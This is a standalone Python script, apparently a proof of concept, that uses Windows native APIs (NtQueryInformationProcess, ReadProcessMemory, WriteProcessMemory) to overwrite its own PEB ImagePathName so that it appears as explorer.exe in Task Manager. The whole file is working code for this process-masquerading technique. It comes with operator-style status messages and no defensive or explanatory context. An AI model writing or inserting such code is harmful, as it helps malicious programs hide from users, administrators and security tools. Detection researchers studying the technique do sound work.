
import ctypes

from ctypes import wintypes



                                                    

class UNICODE_STRING(ctypes.Structure):

    _fields_ = [

        ("Length", wintypes.USHORT),

        ("MaximumLength", wintypes.USHORT),

        ("Buffer", ctypes.c_void_p)

    ]



class RTL_USER_PROCESS_PARAMETERS(ctypes.Structure):

    _fields_ = [

        ("Reserved1", ctypes.c_byte * 16),

        ("Reserved2", ctypes.c_void_p * 10),

        ("ImagePathName", UNICODE_STRING),                     

        ("CommandLine", UNICODE_STRING),                       

                                                        

    ]



class PEB(ctypes.Structure):

    _fields_ = [

        ("Reserved1", ctypes.c_byte * 2),

        ("BeingDebugged", ctypes.c_byte),

        ("Reserved2", ctypes.c_byte * 1),

        ("Reserved3", ctypes.c_void_p * 2),

        ("Ldr", ctypes.c_void_p),

        ("ProcessParameters", ctypes.c_void_p),                     

                                

    ]



class PROCESS_BASIC_INFORMATION(ctypes.Structure):

    _fields_ = [

        ("Reserved1", ctypes.c_void_p),

        ("PebBaseAddress", ctypes.c_void_p),

        ("Reserved2", ctypes.c_void_p * 2),

        ("UniqueProcessId", ctypes.c_void_p),

        ("Reserved3", ctypes.c_void_p)

    ]



                                            

ntdll = ctypes.WinDLL('ntdll')

kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)



                           

ntdll.NtQueryInformationProcess.argtypes = [

    wintypes.HANDLE, wintypes.ULONG, ctypes.c_void_p, wintypes.ULONG, wintypes.PULONG

]

ntdll.NtQueryInformationProcess.restype = wintypes.LONG



                                        

kernel32.ReadProcessMemory.argtypes = [

    wintypes.HANDLE, wintypes.LPCVOID, wintypes.LPVOID, ctypes.c_size_t, ctypes.POINTER(ctypes.c_size_t)

]

kernel32.WriteProcessMemory.argtypes = [

    wintypes.HANDLE, wintypes.LPVOID, wintypes.LPCVOID, ctypes.c_size_t, ctypes.POINTER(ctypes.c_size_t)

]

kernel32.GetCurrentProcess.restype = wintypes.HANDLE





def masquerade_process(new_path: str):

    """Changes the ImagePathName in the PEB for the current process."""

    process_handle = kernel32.GetCurrentProcess()

    

                                     

    pbi = PROCESS_BASIC_INFORMATION()

    return_length = wintypes.ULONG()

    

                                 

    status = ntdll.NtQueryInformationProcess(

        process_handle, 0, ctypes.byref(pbi), ctypes.sizeof(pbi), ctypes.byref(return_length)

    )

    if status != 0:

        print(f"[-] NtQueryInformationProcess failed: {status}")

        return



    peb_addr = pbi.PebBaseAddress

    print(f"[+] PEB Address: 0x{peb_addr:X}")



                                                               

    peb = PEB()

    bytes_read = ctypes.c_size_t()

    if not kernel32.ReadProcessMemory(process_handle, ctypes.c_void_p(peb_addr), ctypes.byref(peb), ctypes.sizeof(peb), ctypes.byref(bytes_read)):

        print("[-] Failed to read PEB.")

        return



    params_addr = peb.ProcessParameters

    print(f"[+] ProcessParameters Address: 0x{params_addr:X}")



                                                                 

    params = RTL_USER_PROCESS_PARAMETERS()

    if not kernel32.ReadProcessMemory(process_handle, ctypes.c_void_p(params_addr), ctypes.byref(params), ctypes.sizeof(params), ctypes.byref(bytes_read)):

        print("[-] Failed to read ProcessParameters.")

        return



    image_path_unicode = params.ImagePathName

    buffer_addr = image_path_unicode.Buffer

    max_len = image_path_unicode.MaximumLength

    print(f"[+] ImagePathName Buffer Address: 0x{buffer_addr:X}")

    print(f"[+] Max Length: {max_len} bytes ({max_len//2} chars)")



                                                 

                                                                       

    new_path_bytes = (new_path.encode('utf-16-le') + b'\x00\x00')

    if len(new_path_bytes) > max_len:

        print(f"[-] New path is too long. Max allowed is {max_len//2-1} characters. Truncating...")

        new_path_bytes = new_path_bytes[:max_len]



                                 

    write_size = len(new_path_bytes)

    

    bytes_written = ctypes.c_size_t()

    if not kernel32.WriteProcessMemory(process_handle, ctypes.c_void_p(buffer_addr), new_path_bytes, write_size, ctypes.byref(bytes_written)):

        print("[-] Failed to write to process memory.")

        return



    print(f"[+] Successfully overwrote ImagePathName with: {new_path}")

    print(f"[+] Bytes written: {bytes_written.value}")

    print("[!] Check Task Manager to see the new process name.")





if __name__ == "__main__":

                                                              

    TARGET_NAME = "C:\\Windows\\System32\\explorer.exe"

    masquerade_process(TARGET_NAME)

    

                                                          

    input("Press Enter to exit...")
